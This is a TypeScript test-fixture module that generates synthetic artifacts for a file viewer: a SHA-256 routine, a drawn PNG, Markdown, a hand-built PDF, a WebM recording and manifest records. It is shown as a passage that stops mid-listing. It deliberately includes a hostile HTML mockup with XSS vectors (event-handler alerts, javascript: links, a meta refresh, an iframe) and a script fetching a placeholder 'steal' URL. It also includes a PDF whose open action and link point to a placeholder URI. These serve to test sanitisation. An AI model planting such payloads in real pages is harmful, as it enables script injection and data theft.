/**
 * Issue #208: synthetic artifacts for the viewer's tests, its preview scenario and its captures.
 * Every byte is made here (a drawn PNG, Markdown, a hostile HTML mockup, JSON, a log); every
 * manifest carries the real size and SHA-256 of its bytes, except the ones that are meant to be
 * wrong. Nothing here is a screenshot or a real project's file.
 */

// ── SHA-256, synchronous (the fake answers synchronously) ─────────────────────────────────────
const K = new Uint32Array([
  0x428a2f98, 0x71374491, 0xb5c0fbcf, 0xe9b5dba5, 0x3956c25b, 0x59f111f1, 0x923f82a4, 0xab1c5ed5, 0xd807aa98, 0x12835b01, 0x243185be, 0x550c7dc3, 0x72be5d74,
  0x80deb1fe, 0x9bdc06a7, 0xc19bf174, 0xe49b69c1, 0xefbe4786, 0x0fc19dc6, 0x240ca1cc, 0x2de92c6f, 0x4a7484aa, 0x5cb0a9dc, 0x76f988da, 0x983e5152, 0xa831c66d,
  0xb00327c8, 0xbf597fc7, 0xc6e00bf3, 0xd5a79147, 0x06ca6351, 0x14292967, 0x27b70a85, 0x2e1b2138, 0x4d2c6dfc, 0x53380d13, 0x650a7354, 0x766a0abb, 0x81c2c92e,
  0x92722c85, 0xa2bfe8a1, 0xa81a664b, 0xc24b8b70, 0xc76c51a3, 0xd192e819, 0xd6990624, 0xf40e3585, 0x106aa070, 0x19a4c116, 0x1e376c08, 0x2748774c, 0x34b0bcb5,
  0x391c0cb3, 0x4ed8aa4a, 0x5b9cca4f, 0x682e6ff3, 0x748f82ee, 0x78a5636f, 0x84c87814, 0x8cc70208, 0x90befffa, 0xa4506ceb, 0xbef9a3f7, 0xc67178f2,
]);
export function sha256Hex(data: Uint8Array): string {
  const h = new Uint32Array([0x6a09e667, 0xbb67ae85, 0x3c6ef372, 0xa54ff53a, 0x510e527f, 0x9b05688c, 0x1f83d9ab, 0x5be0cd19]);
  const len = data.length;
  const padded = new Uint8Array(((len + 9 + 63) >> 6) << 6);
  padded.set(data);
  padded[len] = 0x80;
  const view = new DataView(padded.buffer);
  view.setUint32(padded.length - 8, Math.floor((len * 8) / 2 ** 32));
  view.setUint32(padded.length - 4, (len * 8) >>> 0);
  const w = new Uint32Array(64);
  const rotr = (x: number, n: number) => (x >>> n) | (x << (32 - n));
  for (let off = 0; off < padded.length; off += 64) {
    for (let i = 0; i < 16; i += 1) w[i] = view.getUint32(off + i * 4);
    for (let i = 16; i < 64; i += 1) {
      const a = w[i - 15] as number;
      const b = w[i - 2] as number;
      w[i] = ((w[i - 16] as number) + (rotr(a, 7) ^ rotr(a, 18) ^ (a >>> 3)) + (w[i - 7] as number) + (rotr(b, 17) ^ rotr(b, 19) ^ (b >>> 10))) >>> 0;
    }
    let [a, b, c, d, e, f, g, hh] = h as unknown as number[];
    for (let i = 0; i < 64; i += 1) {
      const t1 =
        ((hh as number) +
          (rotr(e as number, 6) ^ rotr(e as number, 11) ^ rotr(e as number, 25)) +
          (((e as number) & (f as number)) ^ (~(e as number) & (g as number))) +
          (K[i] as number) +
          (w[i] as number)) >>>
        0;
      const t2 =
        ((rotr(a as number, 2) ^ rotr(a as number, 13) ^ rotr(a as number, 22)) +
          (((a as number) & (b as number)) ^ ((a as number) & (c as number)) ^ ((b as number) & (c as number)))) >>>
        0;
      hh = g;
      g = f;
      f = e;
      e = ((d as number) + t1) >>> 0;
      d = c;
      c = b;
      b = a;
      a = (t1 + t2) >>> 0;
    }
    const add = [a, b, c, d, e, f, g, hh] as number[];
    for (let i = 0; i < 8; i += 1) h[i] = ((h[i] as number) + (add[i] as number)) >>> 0;
  }
  return [...h].map((x) => x.toString(16).padStart(8, "0")).join("");
}

// ── A PNG drawn in code (stored deflate blocks, no compression library) ──────────────────────
const CRC = (() => {
  const t = new Uint32Array(256);
  for (let n = 0; n < 256; n += 1) {
    let c = n;
    for (let k = 0; k < 8; k += 1) c = c & 1 ? 0xedb88320 ^ (c >>> 1) : c >>> 1;
    t[n] = c >>> 0;
  }
  return t;
})();
const crc32 = (bytes: Uint8Array) => {
  let c = 0xffffffff;
  for (const b of bytes) c = (CRC[(c ^ b) & 0xff] as number) ^ (c >>> 8);
  return (c ^ 0xffffffff) >>> 0;
};
const u32 = (n: number) => new Uint8Array([(n >>> 24) & 255, (n >>> 16) & 255, (n >>> 8) & 255, n & 255]);
const concat = (parts: Uint8Array[]) => {
  const out = new Uint8Array(parts.reduce((s, p) => s + p.length, 0));
  let at = 0;
  for (const p of parts) {
    out.set(p, at);
    at += p.length;
  }
  return out;
};
const chunk = (type: string, data: Uint8Array) => {
  const t = new TextEncoder().encode(type);
  return concat([u32(data.length), t, data, u32(crc32(concat([t, data])))]);
};
export function png(width: number, height: number, pixel: (x: number, y: number) => [number, number, number]): Uint8Array {
  const raw = new Uint8Array((width * 3 + 1) * height);
  for (let y = 0; y < height; y += 1) {
    raw[y * (width * 3 + 1)] = 0;
    for (let x = 0; x < width; x += 1) raw.set(pixel(x, y), y * (width * 3 + 1) + 1 + x * 3);
  }
  const blocks: Uint8Array[] = [new Uint8Array([0x78, 0x01])];
  for (let at = 0; at < raw.length; at += 65535) {
    const part = raw.subarray(at, Math.min(raw.length, at + 65535));
    const last = at + 65535 >= raw.length ? 1 : 0;
    blocks.push(new Uint8Array([last, part.length & 255, part.length >> 8, ~part.length & 255, (~part.length >> 8) & 255]), part);
  }
  let a = 1;
  let b = 0;
  for (const x of raw) {
    a = (a + x) % 65521;
    b = (b + a) % 65521;
  }
  blocks.push(u32(((b << 16) | a) >>> 0));
  const ihdr = concat([u32(width), u32(height), new Uint8Array([8, 2, 0, 0, 0])]);
  return concat([
    new Uint8Array([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]),
    chunk("IHDR", ihdr),
    chunk("IDAT", concat(blocks)),
    chunk("IEND", new Uint8Array()),
  ]);
}

/** A synthetic "mockup": a lane of five stage boxes over an inspector, in the site's greys and blue. */
export const MOCKUP_PNG = png(240, 150, (x, y) => {
  const box = Math.floor((x - 10) / 45);
  const inLane = y > 20 && y < 50 && x > 10 && x < 230 && (x - 10) % 45 < 40;
  if (inLane) return box === 2 ? [37, 99, 235] : [203, 213, 225];
  if (y > 64 && y < 140 && x > 10 && x < 230) return y < 76 ? [148, 163, 184] : [241, 245, 249];
  return [255, 255, 255];
});
/** A synthetic "screenshot" of a passing check list. */
export const SCREENSHOT_PNG = png(200, 120, (x, y) =>
  y % 24 < 14 && x > 12 && x < 24 ? [22, 163, 74] : y % 24 < 14 && x > 32 && x < 170 ? [148, 163, 184] : [248, 250, 252],
);

const text = (s: string) => new TextEncoder().encode(s);
export const STORYBOARD_MD = text(
  "# Studio visual experience: storyboard (synthetic)\n\n## Visual chapters\n\n1. Overview: one *Needs you* list.\n2. Workflows: connected stage boxes.\n3. Execution focus: **Activity**, Checks, Evidence, Details.\n\n```\nagent → verify → PR\n```\n\n[A link](javascript:alert(1)) stays text.\n",
);
export const CONCEPT_HTML = text(
  `<!doctype html><html><head><meta http-equiv="refresh" content="0;url=https://example.invalid/refresh"><title>Execution focus concept</title><link rel="stylesheet" href="https://example.invalid/x.css"><script>fetch("https://example.invalid/steal")</script>
<style>@import url("https://example.invalid/import.css");:root{--ink:#0f172a;--mint:#0d9488}body{margin:0;font:16px sans-serif;color:var(--ink);background:#f1f5f9}main{padding:40px;max-width:1100px}h1{font-size:30px}.lane{display:grid;grid-template-columns:repeat(5,1fr);gap:12px;margin:28px 0}.lane>b{padding:22px;border-radius:12px;background:#fff;border:1px solid #cbd5e1}.lane>b.on{border:2px solid var(--mint)}.panel{padding:24px;border-radius:12px;background:#fff url(https://example.invalid/bg.png)}</style></head>
<body onload="alert(1)"><main><h1>Execution focus (concept)</h1><p>Agent <strong>working</strong> on <a href="javascript:alert(2)">WIDGET-42</a>.</p>
<div class="lane"><b>Spec</b><b>Approval</b><b class="on">Agent</b><b>Verify</b><b>PR</b></div>
<img src="https://example.invalid/pixel.png" alt="stage lane" onerror="alert(5)"><div class="panel"><ul><li>Activity</li><li>Checks</li><li>Evidence</li></ul>
<table><tr><th>Stage</th><td>Agent</td></tr><tr><th>Next</th><td>Verify</td></tr></table></div>
<iframe src="https://example.invalid/frame"></iframe><svg onload="alert(3)"><script>alert(4)</script><text>x</text></svg><form action="https://example.invalid/post"><input value="typed"></form></main></body></html>`,
);
export const JUNIT_JSON = text(JSON.stringify({ suite: "studio", tests: 1180, failures: 0, skipped: 3, durationMs: 41230 }));
export const REPORT_MD = text(
  "# Report (synthetic)\n\nWhat was found, what changed, measured against the base.\n\n- Visible words: fewer.\n- Clicks: fewer.\n",
);
export const BUILD_LOG = text("$ bun run test\n✓ 1180 passed\n✓ 3 skipped\nDone in 41.2s\n");

/** Two seconds of a generated test pattern (ffmpeg testsrc2, VP8), as base64. */
const PATTERN_WEBM =
  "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";
export const RECORDING_WEBM = Uint8Array.from(atob(PATTERN_WEBM), (c) => c.charCodeAt(0));
/** The same recording padded with a Matroska Void element past 8 MB: a large file that still plays. */
export function largeRecording(): Uint8Array {
  const pad = 8 * 1024 * 1024;
  const out = new Uint8Array(RECORDING_WEBM.length + 9 + pad);
  out.set(RECORDING_WEBM);
  out.set([0xec, 0x01, 0, 0, 0, (pad >>> 24) & 255, (pad >>> 16) & 255, (pad >>> 8) & 255, pad & 255], RECORDING_WEBM.length);
  return out;
}
/** A two-page PDF written by hand; its first page also carries a link and an open action, never used. */
export const RELEASE_PDF = (() => {
  const page = (lines: string[]) =>
    `BT /F1 26 Tf 60 760 Td (${lines[0]}) Tj /F1 13 Tf 0 -40 Td 20 TL ${lines
      .slice(1)
      .map((l) => `(${l}) Tj T*`)
      .join(" ")} ET 0.15 0.39 0.92 rg 60 600 300 14 re f 0.8 0.84 0.9 rg 60 570 420 14 re f`;
  const one = page([
    "Release notes \\(synthetic\\)",
    "What was found, what changed, what was measured.",
    "Drawn read only: no link, form or action of a PDF works here.",
  ]);
  const two = page(["Page two", "The second page of the same file."]);
  const objects = [
    "<< /Type /Catalog /Pages 2 0 R /OpenAction << /S /URI /URI (https://example.invalid/open) >> >>",
    "<< /Type /Pages /Kids [3 0 R 4 0 R] /Count 2 >>",
    "<< /Type /Page /Parent 2 0 R /MediaBox [0 0 595 842] /Resources << /Font << /F1 7 0 R >> >> /Contents 5 0 R /Annots [<< /Type /Annot /Subtype /Link /Rect [60 600 360 614] /A << /S /URI /URI (https://example.invalid/link) >> >>] >>",
    "<< /Type /Page /Parent 2 0 R /MediaBox [0 0 595 842] /Resources << /Font << /F1 7 0 R >> >> /Contents 6 0 R >>",
    `<< /Length ${one.length} >>\nstream\n${one}\nendstream`,
    `<< /Length ${two.length} >>\nstream\n${two}\nendstream`,
    "<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>",
  ];
  let out = "%PDF-1.4\n";
  const at = objects.map((o, i) => {
    const offset = out.length;
    out += `${i + 1} 0 obj\n${o}\nendobj\n`;
    return offset;
  });
  const xref = out.length;
  out += `xref\n0 ${objects.length + 1}\n0000000000 65535 f \n${at.map((n) => `${String(n).padStart(10, "0")} 00000 n \n`).join("")}trailer\n<< /Size ${objects.length + 1} /Root 1 0 R >>\nstartxref\n${xref}\n%%EOF\n`;
  return new TextEncoder().encode(out);
})();

export interface FixtureArtifact {
  listed: Record<string, unknown>;
  bytes: Uint8Array | null;
}
let counter = 0;
const nextId = () => `art_${(++counter).toString(16).padStart(24, "0")}`;

export function artifact(
  filename: string,
  mime: string,
  bytes: Uint8Array | null,
  over: {
    purpose?: string;
    target?: "issue" | "pull";
    number?: number;
    commit?: string | null;
    size?: number;
    sha256?: string;
    createdAt?: string;
    flags?: Record<string, unknown>;
    visibility?: string;
    expiresAt?: string | null;
  } = {},
): FixtureArtifact {
  const id = nextId();
  return {
    bytes,
    listed: {
      manifest: {
        schema: "comforge-artifact/v1",
        id,
        filename,
        mime,
        bytes: over.size ?? bytes?.length ?? 0,
        sha256: over.sha256 ?? (bytes ? sha256Hex(bytes) : "0".repeat(64)),
        createdAt: over.createdAt ?? "2026-12-21T17:29:57.000Z",
        publisher: "example-bot[bot]",
        repository: "example/widgets",
        association: { kind: over.target === "pull" ? "pull-request" : "issue", number: over.number ?? 42, commentId: 1 },
        commit: over.commit ?? null,
        purpose: over.purpose ?? "evidence",
        storage: { provider: "github-issue-artifact", issue: over.number ?? 42, artifactNumber: counter, version: 1 },
        access: { visibility: over.visibility ?? "repository" },
        retention: { expiresAt: over.expiresAt ?? null },
        supersedes: null,
      },
      commentId: 1,
      author: "example-bot[bot]",
      trusted: true,
      expired: false,
      superseded: false,
      revoked: false,
      untrustedReason: null,
      ...(over.flags ?? {}),
    },
  };
}

/** The issue's and the pull request's files for the `artifacts` scenario (issue 42, PR 57). */
export function artifactSet(): { issue: FixtureArtifact[]; pull: FixtureArtifact[]; unmanaged: Record<string, unknown>[] } {
  counter = 0;
  const head = "c0ffee".padEnd(40, "1");
  return {
    issue: [
      artifact("studio-visual-storyboard.md", "text/markdown", STORYBOARD_MD, { purpose: "input" }),
      artifact("execution-focus-concept.html", "text/html", CONCEPT_HTML, { purpose: "input" }),
      artifact("inbox-mockup.png", "image/png", MOCKUP_PNG, { purpose: "input" }),
      artifact("storyboard-v0.md", "text/markdown", text("# Old storyboard\n"), {
        purpose: "input",
